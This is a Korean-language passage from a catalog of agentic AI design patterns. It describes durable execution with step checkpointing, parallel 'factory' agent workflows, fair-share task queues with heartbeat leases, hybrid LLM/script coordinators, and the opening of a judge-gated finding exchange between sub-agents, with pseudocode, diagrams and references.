- [Agents Thinking Fast and Slow: A Talker-Reasoner Architecture](https://arxiv.org/abs/2410.08328) (Christakopoulou, Mourad & Matarić, Google DeepMind, 2024): Talker와 Reasoner가 메모리로 서로 연결돼요.
- [Pipecat](https://github.com/pipecat-ai/pipecat): `LLMWithBackend`. 빠른 대화용 프런트엔드와 도구를 실행하는 느린 백엔드예요.
- [LiveKit Agents](https://github.com/livekit/agents): 실시간 음성 AI 에이전트용 프레임워크예요. Talker 쪽에 써요.
- 관련: [Oracle and Worker Multi-Model Approach](https://oracle-and-worker-multi-model.md/) (worker가 oracle을 기다려요), [Multi-Model Orchestration for Complex Edits](https://multi-model-orchestration-for-complex-edits.md/) (단계가 차례로 실행돼요), [Budget-Aware Model Routing with Hard Cost Caps](https://budget-aware-model-routing-with-hard-cost-caps.md/) (역할마다 모델과 비용 한도를 정해요), [Seamless Background-to-Foreground Handoff](https://seamless-background-to-foreground-handoff.md/) (사람이 백그라운드 작업을 넘겨받아요), [Voice Agent Turn-Taking & Barge-In Handling](https://voice-agent-turn-taking-barge-in.md/) (음성 쪽의 끼어들기예요. Reasoner 실행은 이것을 따라야 해요)

---

## Durable Execution & Step Checkpointing

`durable-execution-step-checkpointing` · [View Original →](https://agentic-patterns.com/patterns/durable-execution-step-checkpointing/)

> durable step history를 replay하여 crash, rate limit, 승인 대기로 멈춘 agent run을 마지막 완료 step부터 재개하고, 완료된 LLM 호출이나 커밋된 side effect는 반복하지 않음

### Diagrams & Code

```mermaid
flowchart LR
    W["Deterministic workflow code"] -->|"emit command"| H[("Append-only event history")]
    H -->|"dispatch step"| S["Step worker: LLM call, tool call, token exchange"]
    S -->|"record result once"| H
    E["Timer, signal, or approval event"] -->|"wake"| H
    H -->|"replay recorded results"| W
    X["Crash, rate limit, or deploy"] -.->|"resume"| W
```

```javascript
workflow refund_order(order_id):
    # Coordinator: no clocks, randomness, or I/O in this function.
    draft = step("draft-reply", () => call_llm(order_id))
    wait_for_event("refund-approved", timeout="3 days")

    step("charge-refund",
         () => charge(order_id, draft.amount, key=f"refund:{order_id}"),
         compensate=[cancel_refund])
    step("notify", () => send_email(order_id, draft.body))

step(name, action, compensate=[]):
    if history.has(name): return history.result(name)   # replay
    result = run_with_retries(action)                    # may run more than once
    history.append(name, result, compensate)

on_workflow_failure():
    for s in reverse(history.completed_steps):
        if s.compensate: run_with_retries(s.compensate)
```

### Problem

agent workflow는 LLM 호출, tool 호출, token 교환, 쓰기로 이어진 side effect의 사슬임. worker crash나 redeploy, provider rate limit, 이틀 걸리는 사람의 환불 승인 등으로 run이 중간에 멈출 수 있음. 처음부터 재시작하면 완료된 LLM 호출 비용을 다시 내고 이메일이나 결제를 중복 실행함. 대기 중 프로세스를 유지하면 메모리와 연결을 점유하고 deploy 시 멈추며, 수작업 checkpoint 파일은 workflow마다 복구 코드가 필요하고 side effect와 checkpoint 사이의 crash 시 효과가 반복됨.

### Solution

run을 I/O, 시계, 난수 없이 다음 step만 결정하는 deterministic workflow code와, LLM 추론, tool/API 호출, OAuth token 교환, DB 쓰기 등 외부와 닿는 모든 일을 하는 step(activity)으로 나눔. engine은 step을 실행하고 결과를 append-only event history에 기록함. crash 후 engine은 workflow code를 처음부터 다시 실행하며 기록된 step 결과를 공급하는 replay를 하므로 완료된 step은 다시 실행되지 않음. sleep과 외부 이벤트도 기록되어 workflow가 프로세스 없이 몇 시간에서 며칠간 hibernate 가능함. 안전한 replay를 위해 논리 작업마다 시도 횟수가 아닌 비즈니스 작업(order id + 작업) 기반 idempotency key를 쓰고, 변경 step마다 compensation을 등록해 뒤쪽 실패 시 완료된 쓰기를 역순으로 되돌림(saga 방식, Cloudflare Workflows의 rollback handler).

### When to use

- agent run이 몇 분에서 며칠에 걸치고 sleep, poll, 사람 승인 대기를 포함하는 경우
- 앞선 step이 이미 커밋된 뒤 한 step이 일시적으로 실패할 수 있는 경우(LLM rate limit, provider timeout, worker deploy)
- 완료된 step 재실행이 비싸거나 위험한 경우(중복 LLM 호출, 이메일, 결제 등)
- 뒤쪽 tool의 실패 시 앞선 외부 쓰기를 되돌려야 하는 경우

### Avoid when

- 저렴한 read-only step으로 된 짧은 요청이라 in-process retry loop로 충분한 경우
- 변경 step을 idempotent하게 만들 수 없어 replay가 side effect를 중복시키는 경우
- 팀이 deterministic coordinator code와 durable store를 유지할 수 없는 경우

### Trade-offs: Pros

- crash, deploy, rate limit의 비용이 최대 진행 중이던 step 하나로 제한됨
- 긴 대기 동안 프로세스, 연결, thread를 점유하지 않음
- 완료된 LLM 호출과 커밋된 쓰기가 반복되지 않음
- history가 무엇이 언제 어떤 결과로 실행됐는지에 대한 audit trail이 됨

### Trade-offs: Cons

- workflow code가 deterministic해야 하고, 진행 중 run에는 코드 변경을 위한 versioning 전략이 필요함
- engine이라는 인프라 추가 필요(hosted 또는 self-run 서버, 또는 transactional DB)
- 기록된 history에 크기 제한이 있어 큰 payload는 다른 곳에 저장해야 함
- replay로 디버깅이 어려워짐: 같은 코드가 여러 번 실행되고 마지막 실행만 실제 작업을 함

### How to use it

1. **조정과 효과를 나눠요.** 각 LLM 호출, tool 호출, 시계 읽기, 랜덤 값을 step 안으로 옮겨요. workflow 코드는 step의 순서만 정하고, 기록된 결과에 따라 분기만 해요.
2. **step 이름을 결정적으로 정해요.** 엔진은 step 식별자로 기록된 결과를 맞춰요. 이름에 타임스탬프가 들어가면, step이 다시 실행돼요.
3. **상태는 step 결과로만 만들어요.** workflow는 step 사이에 잠들 수 있고, 이때 메모리 안의 상태를 모두 잃을 수 있어요. step이 바꾼 변수에 의존하지 마세요.
4. **모든 변경에 키를 붙여요.** 멱등성 키를 받는 제공자에게는 키를 넘겨요. 키를 받지 않는 제공자는 먼저 원격 상태를 읽고, 작업이 이미 끝났으면 바로 반환해요.
5. **모든 대기에 한도를 둬요.** sleep과 이벤트 대기에 timeout을 줘요. 승인 단계에는 [Human-in-the-Loop Approval Framework](https://human-in-loop-approval-framework.md/)를 써요. 그리고 [Exact-Action Authorization Binding](https://exact-action-authorization-binding.md/)으로 승인을 정확한 동작에 묶어요.
6. **기록에 한도를 둬요.** step이 많이 쌓이면, 새 실행을 시작하고 필요한 상태만 넘겨요(Temporal은 이것을 Continue-As-New라고 불러요). 큰 step 출력은 기록 밖에 저장하고, 참조만 남겨요.
7. **멈춘 실행을 감시해요.** 오지 않는 이벤트를 기다리는 workflow에는 timeout과 외부 점검이 필요해요. 예: [Dead-Man's Switch for Scheduled Agent Jobs](https://dead-mans-switch-for-scheduled-agent-jobs.md/).

### Evidence

- **근거 등급:** `high` (서로 독립된 프로덕션 엔진 3개가 같은 메커니즘과 실패 모드를 문서로 설명해요)
- **가장 가치 있는 발견:**
  - Temporal은 이벤트 기록에서 워크플로를 다시 재생해요. Temporal 문서는 직접 호출한 `Date.now()`, 랜덤 값, Activity 밖의 네트워크 호출을 비결정성 오류의 원인으로 꼽아요. 또 LLM 호출을 Activity 작업으로 분류해요. 재생할 때 Temporal은 기록된 결과를 다시 써요.
  - Cloudflare는 각 LLM 호출과 도구 호출을 "a self-contained, individually retryable unit of work"(독립적이고 개별로 재시도할 수 있는 작업 단위)로 설명해요. 스텝이 "might be retried multiple times"(여러 번 재시도될 수 있다)고 밝혀요. 또 saga 방식의 보상으로 롤백 핸들러를 제공해요. 롤백 핸들러는 스텝 시작의 역순으로 실행해요.
  - DBOS는 어노테이션을 단 워크플로와 스텝을 Postgres에 체크포인트로 저장해요. DBOS는 "from the last completed step"(마지막으로 완료한 스텝부터) 다시 시작해요. DBOS는 "unreliable or non-deterministic APIs"(신뢰할 수 없거나 비결정적인 API)에 기대는 에이전트 운영을 주요 사용 사례로 꼽아요.
  - Brandur Leach의 idempotency key 글은 복구 지점 모델을 제공해요. 먼저 결과를 키에 연결해 저장해요. 같은 키가 다시 오면, 저장한 결과를 돌려줘요.
- **검증 안 됨 / 불명확:** LLM 호출을 건너뛰어 에이전트가 얼마나 절약하는지 측정한 출처는 없어요. 세 엔진 모두 외부 효과의 exactly-once를 약속하지 않아요. 세 엔진 모두 멱등한 스텝에 의존해요. Saga 논문(1987)은 여러 서비스에 걸친 트랜잭션의 보상을 설명해요. 이 논문은 에이전트 워크플로를 다루지 않아요.

### References

- [Temporal Workflows](https://docs.temporal.io/workflows): event history를 다시 실행(replay)해서 결정적(deterministic) workflow를 조율해요.
- [Cloudflare Workflows](https://developers.cloudflare.com/workflows/): 재시도와 `waitForEvent`를 써서 여러 단계를 지속적으로(durable) 실행해요.
- [DBOS Transact (Python)](https://github.com/dbos-inc/dbos-transact-py): Python workflow와 agent를 데이터베이스 기반으로 지속 실행해요.
- [Brandur Leach: Idempotency Keys](https://brandur.org/idempotency-keys): 원자적 부수 효과(side effect)를 위한 idempotency key와 복구 지점을 설명해요.
- Garcia-Molina, H. & Salem, K. (1987). *Sagas*. 여러 서비스에 걸친 트랜잭션에서 보상(compensation) 기반 롤백의 시작점이에요.
- 관련 패턴: [Filesystem-Based Agent State](https://filesystem-based-agent-state.md/) (agent가 쓰는 checkpoint), [Exact-Action Authorization Binding](https://exact-action-authorization-binding.md/) (실제로 실행하는 action에 묶인 승인), [Human-in-the-Loop Approval Framework](https://human-in-loop-approval-framework.md/) (durable wait가 기다리는 관문), [Dead-Man's Switch for Scheduled Agent Jobs](https://dead-mans-switch-for-scheduled-agent-jobs.md/) (멈춘 실행을 감지해요)

---

## Factory over Assistant

`factory-over-assistant` · [View Original →](https://agentic-patterns.com/patterns/factory-over-assistant/)

> 한 agent를 지켜보는 대신 tests, builds 같은 자동 피드백 루프를 갖춘 여러 자율 agent를 병렬로 띄우고 나중에 확인함.

### Diagrams & Code

```mermaid
graph TD
    subgraph Assistant_Old["Assistant Model (Old)"]
        A1[Human] <-->|Sidebar ping-pong| B1[Agent]
        B1 -->|One task at a time| C1[Results]
    end

    subgraph Factory_New["Factory Model (New)"]
        A2[Human] -->|Spawn tasks| B2[Agent 1]
        A2 -->|Spawn tasks| B3[Agent 2]
        A2 -->|Spawn tasks| B4[Agent 3]
        B2 -->|Automated feedback loops| C2[Results]
        B3 -->|Automated feedback loops| C3[Results]
        B4 -->|Automated feedback loops| C4[Results]
        A2 -->|Check in periodically| C2
        A2 -->|Check in periodically| C3
        A2 -->|Check in periodically| C4
    end

    style B1 fill:#ffcdd2,stroke:#c62828
    style B2 fill:#c8e6c9,stroke:#2e7d32
    style B3 fill:#c8e6c9,stroke:#2e7d32
    style B4 fill:#c8e6c9,stroke:#2e7d32
```

```yaml
# Assistant model (old)
time_distribution:
  watching_agent_work: 80%
  actual_development: 20%

# Factory model (new)
time_distribution:
  setting_up_automated_loops: 30%
  spawning_and_orchestrating: 20%
  review_and_integration: 50%
```

```javascript
# Old workflow (assistant)
user → agent → user → agent → user → agent → result

# New workflow (factory)
user → spawn(agent1) + spawn(agent2) + spawn(agent3)
→ do something else
→ check back later
→ integrate results
```

### Problem

sidebar에서 agent와 1:1로 일하며 지켜보고 주고받는 assistant 모델은 생산성과 확장성을 제한한다. 모델이 더 자율적이고 유능해질수록 사람이 피드백 루프로서 병목이 된다. sidebar에서 지켜보면 한 번에 agent 하나만 실행할 수 있다.

### Solution

assistant 모델에서 factory 모델로 전환한다. 여러 자율 agent를 서로 다른 작업에 보내 병렬로 실행한다. 30-60분 뒤에 주기적으로 상태를 확인한다. 사람은 피드백 루프가 되는 대신 tests, builds, skills 같은 자동 피드백 루프를 만드는 데 집중한다. 병렬성과 자율성에 맞춰 최적화하고, 상위 수준의 orchestration과 리뷰를 맡는다. GPT-5.2처럼 45분 이상 자율 작업하는 모델이라면 10개를 띄우고 나중에 한꺼번에 확인할 수 있다.

### When to use

- 모델이 오랫동안 자율적으로 작업할 수 있음
- tests, builds, linters가 사람 없이 agent 출력을 검증할 수 있음
- 동시에 실행할 독립 작업이 많음

### Avoid when

- 무엇을 원하는지 아직 모르는 탐색적 작업
- 작업에 잦은 사람의 지도나 문서화되지 않은 도메인 지식이 필요함
- 대화형 피드백이 더 빠른 짧은 반복 작업

### Trade-offs: Pros

- 대규모 병렬화: 여러 agent를 동시에 실행
- 사람 시간의 더 나은 활용: 지켜보기 대신 orchestration에 집중
- 모델 능력에 따라 확장: 모델이 자율적일수록 factory 효과가 커짐
- 지연 감소: 각 단계 완료를 기다리지 않음
- 처리량 증가: 여러 작업을 병렬로 완료

### Trade-offs: Cons

- 통제력 상실: 실시간으로 agent를 조정할 수 없음
- 피드백 지연: 문제를 30-60분 동안 못 볼 수 있음
- 준비 부담: 견고한 자동 피드백 루프가 필요함
- 디버깅이 어려움: 문제가 생기면 과정이 잘 보이지 않음
- 도구 요구: 좋은 모니터링과 확인 수단이 필요함

### How to use it

**어시스턴트에서 팩토리로 바꾸기:**

**1. 시간을 쓰는 방식을 바꿔요:**

(코드는 위 Diagrams & Code에 있어요)

**2. 자동 피드백 루프를 만들어요:**

직접 피드백 루프가 되는 대신, 아래를 준비해요:

- 에이전트가 자동으로 실행하는 테스트 명령
- 정확성을 확인하는 빌드 명령
- 자주 하는 작업을 담은 Skills
- 에이전트가 쓰는 린터와 포매터

**3. 모드마다 맞는 모델을 써요:**

- **Interactive mode**: 빠른 작업에는 Opus 같은 "trigger happy" 모델을 써요
- **Factory mode**: 자율 작업에는 GPT-5.2 같은 "lazy"하고 리서치 중심인 모델을 써요

**4. 비동기 워크플로를 받아들여요:**

(코드는 위 Diagrams & Code에 있어요)

**AMP의 실제 예시:**

AMP는 에디터 확장(VS Code와 JetBrains)을 종료해요. AMP는 아래처럼 생각해요:

- 최전선에 있는 1%의 개발자는 작업의 20%만 에디터에서 해요
- AMP는 이 비율을 10%나 1%까지 줄이려고 해요
- 최전선 개발에서 사이드바는 끝났어요
- 팩토리 모델을 쓰면 자율 모델을 더 효과적으로 쓸 수 있어요

**다른 프로덕션 구현:**

- **Anthropic Claude Code**: `--worktree` 플래그로 격리된 git worktree에서 병렬 에이전트 세션을 실행해요
- **GitHub Agentic Workflows**: 에이전트가 작업마다 브랜치를 나눠 CI/CD에서 실행돼요
- **Cursor Background Agent**: 클라우드 기반 자율 개발이고, PR을 자동으로 만들어요

[Background Agent with CI Feedback](https://background-agent-ci.md/)과 달라요. 그 패턴은 CI 루프로 확인하는 백그라운드 에이전트 하나를 실행해요. 이 패턴은 많은 에이전트를 병렬로 띄우고 사람의 역할을 바꾸는 것이에요. [Rich Feedback Loops](https://rich-feedback-loops.md/)와도 달라요. 그 패턴은 피드백 채널 자체를 설계해요. 이 패턴은 그런 루프가 이미 있다고 보고, 누가 몇 개의 에이전트를 실행하는지를 바꿔요.

### References

- [Raising an Agent Episode 9: The Assistant is Dead, Long Live the Factory](https://www.youtube.com/watch?v=2wjnV6F2arc) - AMP (Thorsten Ball, Quinn Slack, 2026-01-22). [ampcode.com/podcast/episode-9](https://ampcode.com/podcast/episode-9)에서도 볼 수 있어요.
- [Raising an Agent Episode 10](https://ampcode.com/podcast/episode-10) - AMP, 2026-02-05: 에디터 확장 기능의 종료를 알려요 ("사이드바 시대가 끝나고 있어요").
- [The Coding Agent Is Dead](https://ampcode.com/news/the-coding-agent-is-dead) - AMP, 2026-02-19: Amp for VS Code와 Amp for JetBrains의 종료를 알리는 글이에요.
- [OpenDevin: An Open Platform for AI Software Developers](https://arxiv.org/abs/2407.16741) - Wang et al., 2024 (나중에 이름을 OpenHands로 바꿨어요)
- [AutoGen: Enabling Next-Gen LLM Applications via Multi-Agent Conversation](https://arxiv.org/abs/2308.08155) - Wu et al. (Microsoft Research), 2023
- [CAMEL: Communicative Agents for Mind Exploration](https://arxiv.org/abs/2303.17760) - Li et al., 2023
- 관련 패턴: [Agent Modes by Model Personality](https://agent-modes-by-model-personality.md/), [Rich Feedback Loops](https://rich-feedback-loops.md/)

---

## Fair-Share Task Queues with Heartbeat Leases

`fair-share-task-queues-with-heartbeat-leases` · [View Original →](https://agentic-patterns.com/patterns/fair-share-task-queues-with-heartbeat-leases/)

> weighted deficit-round-robin 스케줄링으로 공유 agent fleet에 작업을 분배하고, heartbeat lease와 dead-letter 재시도로 죽은 worker에서 복구함.

### Diagrams & Code

```javascript
dispatch(task):
    eligible = workers where capabilities ⊇ task.required
    candidate = argmax(w.deficit - w.in_flight_load for w in eligible)
    candidate.lease = {task, expires: now() + LEASE_TTL}
    assign(task, candidate)

heartbeat(worker):          # worker-side, every interval
    renew(worker.lease)

reconciler():               # dispatcher-side, every RECONCILE_INTERVAL
    for lease in leases where now() > lease.expires:
        task = lease.task
        task.attempts += 1
        if task.attempts > MAX_RECLAIMS:
            dead_letter(task)
        else:
            dispatch(task)   # reassign to another eligible worker
```

### Problem

자율 agent fleet이 공유 task queue에서 작업을 가져가면 세 가지 실패가 함께 나타난다. 단순 round-robin은 비용이 아닌 개수로 분배해서 불공정하고, 작업 중 crash한 worker는 task를 영원히 점유하며(lost lease), 반복 실패하는 poison task는 끝없이 재시도된다. Celery, Sidekiq, SQS 같은 기존 시스템은 프로세스용으로 이를 해결하지만, agent 작업은 오래 걸리고 기본적으로 non-idempotent이며 LLM agent의 실패는 깔끔한 예외가 아니라 hang인 경우가 많다.

### Solution

task queue와 agent fleet 사이의 dispatch 계층에 세 가지 메커니즘을 합친다. 첫째, weighted deficit round-robin: 각 worker는 용량 weight에 비례해 매 cycle deficit credit을 쌓고, dispatcher는 deficit이 가장 크고 진행 중 부하가 가장 낮은 worker에 다음 task를 준다. 둘째, dispatch 시점의 capability matching: task의 요구 capability를 모두 가진 worker만 후보로 삼고 그 안에서 deficit 순서를 적용한다. 셋째, heartbeat lease와 dead-lettering: worker는 작업 중 lease를 갱신해야 하고, heartbeat가 멈추면 dispatcher가 task를 회수해 재할당하거나 N번 회수 후 dead-letter로 표시한다. 주기적으로 도는 reconciler loop가 복구를 주기적이고 한정된 방식으로 만들어 스케줄러를 fault-tolerant하게 한다.

### When to use

- 여러 stateless 또는 semi-stateless agent가 하나의 공유 task queue에서 작업을 가져감
- 작업 비용과 worker 용량이 달라서 단순 round-robin이 일부 worker를 굶기거나 과부하시킴
- worker가 작업 중 crash 또는 hang하고, 사람 개입 없이 작업을 재할당해야 함

### Avoid when

- agent 하나가 작업을 순차 처리하고 queue가 짧게만 존재함
- 외부로 꺼낼 수 없는 특정 worker의 로컬 상태에 작업이 묶여 있음

### Trade-offs: Pros

- 개수가 아닌 비용 기준의 공정한 분배
- 운영자 개입 없이 crash 또는 hang한 worker에서 자동 복구
- 하나의 스케줄링 규칙이 least-loaded, round-robin, weighted 변형을 모두 포괄함

### Trade-offs: Cons

- 회수 후 task를 재실행할 수 있어야 하며, 진짜 non-idempotent task는 외부 journal이 필요함
- reconciler가 또 하나의 구성 요소가 되어 자체 모니터링이 필요함
- heartbeat 트래픽이 fleet 크기에 선형으로 증가함

### How to use it

- **언제:** 공유 backlog(PR 리뷰, 데이터 작업, 모니터링 점검)에 coding/ops 에이전트를 둘 이상 실행하고, 작업 시간이 크게 다를 때 써요.
- **사전 조건:** 작업은 외부에서 확인할 수 있어야 해요. 그래야 회수한 작업을 다시 실행하거나 부분 결과를 버릴 수 있어요. 또 worker는 heartbeat를 적은 비용으로 보낼 수 있어야 해요.
- **구현 참고:**
  - `LEASE_TTL`을 heartbeat 간격의 2–3배로 설정해요. 그러면 heartbeat를 한 번 놓쳐도 잘못된 회수가 생기지 않아요.
  - dead-letter 기준값을 모니터링에서 보이게 해요. dead-letter 수가 늘면, 그것이 어떤 작업 유형이 계속 실패한다는 가장 좋은 신호예요.
  - worker의 capability 집합은 크게 나눠요(3–6개 capability). 세밀하게 매칭하면 처리 가능한 worker 집합이 줄어들고, starvation이 다시 생겨요.

### Evidence

- **근거 등급:** `medium`
- **가장 가치 있는 발견:**
  - Deficit round-robin은 확립된 스케줄링 방식이에요(Shreedhar & Varghese, 1995). 작업당 O(1) 처리로 공정한 대역폭 배분을 제공해요. 이 방식을 에이전트 작업 배분에 적용해도 같은 성질이 유지돼요.
  - Lease-with-heartbeat 복구는 ZooKeeper 세션과 Kubernetes 노드 lease가 쓰는 메커니즘과 같아요. 여기서는 작업 단위로 맞춰 적용해요.
  - Dead-letter queue는 메시지 시스템의 표준 관행이에요. 회수 시도 횟수에 상한을 두면 poison task의 재시도 폭주를 막아요.
- **검증되지 않음 / 불분명:** 악의적인 워커(lease는 갱신하지만 작업을 진행하지 않는 워커)가 있을 때의 동작은 heartbeat 외에 진행 확인 신호가 필요해요.

### References

- 참조 구현: [agent-decentralized-task-allocation-framework](https://github.com/Retsumdk/agent-decentralized-task-allocation-framework) — TypeScript, 의존성 없음, MIT (기여자 소유, 공개함).
- Shreedhar, M. & Varghese, G., "Efficient Fair Queuing using Deficit Round Robin" (SIGCOMM '95) — deficit round-robin의 기원이에요.
- Kleppmann, M., *Designing Data-Intensive Applications* — lease와 fencing 설명 (Ch. 8).
- 이 카탈로그의 관련 패턴: [Dead Man's Switch for Scheduled Agent Jobs](https://dead-mans-switch-for-scheduled-agent-jobs.md/).

---

## Hybrid LLM/Code Workflow Coordinator

`hybrid-llm-code-workflow-coordinator` · [View Original →](https://agentic-patterns.com/patterns/hybrid-llm-code-workflow-coordinator/)

> workflow마다 LLM 또는 code script를 coordinator로 고를 수 있게 해서, LLM으로 프로토타입을 만들고 결정성이 중요해지면 리뷰된 code로 옮김.

### Diagrams & Code

```yaml
# LLM-driven (default, fastest to iterate)
coordinator: llm

# Code-driven (deterministic, goes through code review)
coordinator: script
coordinator_script: scripts/pr_merged.py
```

```mermaid
graph LR
    A[Trigger] --> B{Coordinator Type}
    B -->|llm| C[LLM Orchestrates]
    B -->|script| D[Script Orchestrates]
    C --> E[Tool Calls]
    D --> E
    D -.optional.-> F[Subagent LLM]
    E --> G[Result]

    style C fill:#e3f2fd,stroke:#1976d2,stroke-width:2px
    style D fill:#e8f5e9,stroke:#388e3c,stroke-width:2px
```

```python
# Handler that supports both coordinators
def execute_workflow(trigger, config):
    if config.get("coordinator") == "script":
        # Code-driven: deterministic, goes through review
        script = config["coordinator_script"]
        return run_python_script(script, trigger)
    else:
        # LLM-driven: flexible, fast iteration
        prompt = load_prompt(config["prompt"])
        tools = load_tools(config["tools"])
        return llm_orchestrate(trigger, prompt, tools)
```

```python
# scripts/pr_merged.py
def handler(trigger, tools, virtual_files, subagent):
    # Same tools, trigger data, virtual files as LLM
    messages = tools.slack.get_messages(limit=10)

    pr_urls = extract_pr_urls(messages)
    statuses = [tools.github.get_status(url) for url in pr_urls]

    for msg, status in zip(messages, statuses):
        if status in ["merged", "closed"]:
            tools.slack.add_reacji(msg, "merged")

    # Can use LLM selectively if needed
    # summary = subagent.summarize(statuses)
```

### Problem

LLM 기반 workflow는 non-deterministic이라 잘 만든 prompt도 예측 못한 결과를 낼 수 있다. PR 상태에 따라 Slack 메시지에 emoji를 다는 작업처럼 가끔의 오류도 허용 안 되는 경우가 있다. 반면 LLM workflow는 프로토타입이 빠르고 많은 경우에 잘 동작한다. 실험할 때의 유연성과 중요할 때의 결정성이 둘 다 필요하다.

### Solution

설정 가능한 coordinator 파라미터로 LLM 기반과 code 기반 workflow를 모두 지원한다. coordinator: llm이면 handler가 prompt, tools, virtual files를 불러오고 LLM이 호출할 tool을 정한다. coordinator: script이면 custom Python script가 workflow를 제어하며, LLM과 같은 tools, trigger data, virtual files에 접근하고 필요할 때 subagent tool로 LLM을 부를 수 있다. 진행 방식은 1) LLM으로 시작, 2) 실패 관찰, 3) Claude Code로 prompt를 code로 한 번에 재작성, 4) 리뷰를 거쳐 결정적 동작으로 배포 순이다. 이 패턴은 neural 추론(LLM)과 symbolic 계산(code)을 합치면 더 신뢰할 수 있다는 neuro-symbolic AI 원리에 기반한다.

### When to use

- workflow가 빠른 LLM 프로토타입으로 시작함
- 일부 workflow는 가끔의 LLM 오류도 허용할 수 없음
- 핵심 workflow 로직은 code review를 거쳐야 함

### Avoid when

- 처음부터 결정적인 작업이라 바로 code를 쓰면 됨
- 항상 LLM이 필요한 매우 탐색적인 작업

### Trade-offs: Pros

- 두 방식의 장점: 프로토타입 때 LLM의 유연성, 성숙하면 code의 결정성
- Token 효율: tool별 API 호출 대신 code 실행으로 token을 크게 줄일 수 있음(Anthropic 사례 98.7% 감소, 150,000에서 2,000 tokens, 단 coordinator 선택 자체가 아닌 code 실행에 관한 수치)
- 쉬운 전환: prompt에서 script로 한 번에 재작성
- 같은 능력: script도 모든 tool에 접근하고 subagent로 LLM 사용 가능
- Code review: 핵심 workflow가 표준 리뷰를 거침
- 점진적 개선: 처음부터 과하게 설계하지 않음

### Trade-offs: Cons

- 두 코드 경로: LLM handler와 script handler를 모두 유지해야 함
- 재작성 비용: LLM에서 script로 옮기는 시간 투자
- 덜 동적임: script는 prompt보다 바꾸기 어려움

### How to use it

**구현:**

(코드는 위 Diagrams & Code에 있어요)

**스크립트는 LLM과 같은 기능을 가져요:**

(코드는 위 Diagrams & Code에 있어요)

**각각을 언제 쓰나요:**

| 이럴 때 **LLM-driven**을 써요... | 이럴 때 **Code-driven**을 써요... |
|---|---|
| 새 워크플로를 프로토타이핑할 때 | 오류를 받아들일 수 없을 때 |
| 로직이 자주 바뀔 수 있을 때 | 결정성이 필요할 때 |
| 가끔 생기는 실패를 받아들일 수 있을 때 | 워크플로가 안정적일 때 |
| 빠른 반복이 중요할 때 | 코드 리뷰 과정이 필요할 때 |

**전환 경로:**

1. `coordinator: llm`으로 프로토타입을 만들어요.
2. 배포하고 실패 유형을 관찰해요.
3. 실패가 문제가 되면, Claude Code에 요청해요: "Rewrite this workflow as a script"
4. 설정을 `coordinator: script`로 바꿔요.
5. PR이 리뷰를 거치고, 확신을 갖고 merge해요.

### References

- [Building an internal agent: Code-driven vs LLM-driven workflows](https://lethain.com/agents-coordinators/) - Will Larson (Imprint, December 31, 2025)
- [PAL: Program-Aided Language Models](https://arxiv.org/abs/2211.10435) - Gao et al. (ICLR 2023)
- [Code execution with MCP](https://www.anthropic.com/engineering/code-execution-with-mcp) - Anthropic Engineering (November 4, 2025): API tool call 대신 code execution을 쓰면 token이 98.7% 줄었다고 보고해요(150,000에서 2,000 tokens로).
- 관련: [Code-over-API Pattern](https://code-over-api-pattern.md/) — 도구별 API call 대신 code를 쓰자는 token 논거예요. 이 coordinator 선택은 이 논거를 이어받아요. 그 pattern과의 차이: 이 pattern은 도구를 어떻게 부르는지가 아니라, 누가 workflow를 조율하는지를 다뤄요.
- 관련: [Deterministic Zero-LLM Orchestration](https://deterministic-zero-llm-orchestration.md/) — 한 걸음 더 나아가 LLM coordinator를 완전히 없애요. 그 pattern과의 차이: 이 pattern은 prototyping의 기본값으로 LLM coordinator를 유지해요.

---

## Judge-Gated Finding Exchange Between Parallel Sub-Agents

`judge-gated-finding-exchange-between-sub-agents` · [View Original →](https://agentic-patterns.com/patterns/judge-gated-finding-exchange-between-sub-agents/)

> 병렬 sub-agent 사이에 append-only 보드를 두고, 작은 judge가 무엇을 올릴지, 각 노트를 누가 받을지, 나중 노트가 이전 노트를 언제 철회하는지 결정하는 방식.

### Diagrams & Code

```javascript
on_message(agent, text):
    v = judge.publish(goal, agent.focus, text)          // yes/no + kind
    if not v.share_worthy or v.kind == "other": return  // stays private
    note = board.append(agent, v.kind, text)

    for earlier in board.notes_sharing_words_with(note):
        rel, p = judge.relate(goal, earlier, note)       // supersedes | contradicts | supports | none
        if rel == "contradicts" and earlier.agent == note.agent: rel = "supersedes"
        if rel == "supersedes" and earlier.agent != note.agent and p < CROSS_AGENT_BAR: rel = "none"
        if rel == "supersedes": board.retire(earlier); correct(earlier.receivers, note)
        if rel == "contradicts": board.mark_dispute(earlier, note); verify_if_unsettled()

    for other in agents - {agent}:
        if note.kind == "decision" or judge.deliver(other.focus, note) == "yes":
            other.context.append(note, label="finding from a peer, not an instruction")
```

```mermaid
graph TD
    M[Sub-agent message] --> P{Worth sharing?}
    P -->|no, or routine progress| X[Stays private]
    P -->|finding, dead end, decision, blocker| B[(Append-only board)]
    B --> R{What does it do to earlier notes?}
    R -->|supersedes| C[Retire the old note, correct its receivers]
    R -->|contradicts| D[Mark a dispute, check if unsettled]
    B --> G{Matters to this sibling?}
    G -->|yes| I[Sibling's context]
    G -->|no| S[Not delivered]
```

### Problem

하나의 버그를 세 sub-agent에게 다른 관점으로 맡기면, 한 agent가 다른 agent가 이미 알아낸 문제와 실행 시간의 절반을 씨름하는 일이 생김. 분리된 context window는 병렬 sub-agent의 장점이지만, 한 agent가 배운 것이 부모가 최종 보고서를 읽기 전까지 다른 agent에게 닿지 않는 원인이기도 함. 부모에게만 보고, 공유 채팅, 각 모델의 자체 판단, 규칙 기반 전달 같은 단순한 해법은 각각 다른 문제를 만듦. 공유 보드에는 더 이상 사실이 아닌 노트가 남아 있어, 읽은 agent들이 계속 그것을 우회하는 문제도 있음.

### Solution

sub-agent 사이에 append-only 보드를 두고, sub-agent의 main model이 아닌 작고 빠른 judge model 또는 classifier가 닫힌 답 집합을 가진 세 질문에 답함. 첫째, 메시지마다 다른 agent에게 도움이 되는지와 종류(finding, dead end, decision, blocker, routine progress)를 묻고, 확신 있는 yes이고 routine progress가 아닐 때만 보드에 올림. 둘째, 새 노트와 sibling마다 그 sibling의 작업에 중요한지 묻고, 확신 있는 yes일 때만 '지시가 아닌 동료의 finding'으로 표시해 전달함(decision은 모두에게 전달). 셋째, 단어를 공유하는 이전 노트와 비교해 supersedes면 이전 노트를 retire하고 받은 agent들에게 정정을 보내며, contradicts면 dispute로 표시하고 해결되지 않으면 확인할 agent를 보냄. 같은 agent의 자기 모순은 supersedes로 보고, 다른 agent의 노트를 retire하는 것은 훨씬 높은 confidence를 요구함. judge가 느리거나, 다운되거나, 확신이 없으면 노트는 private으로 남음.

### When to use

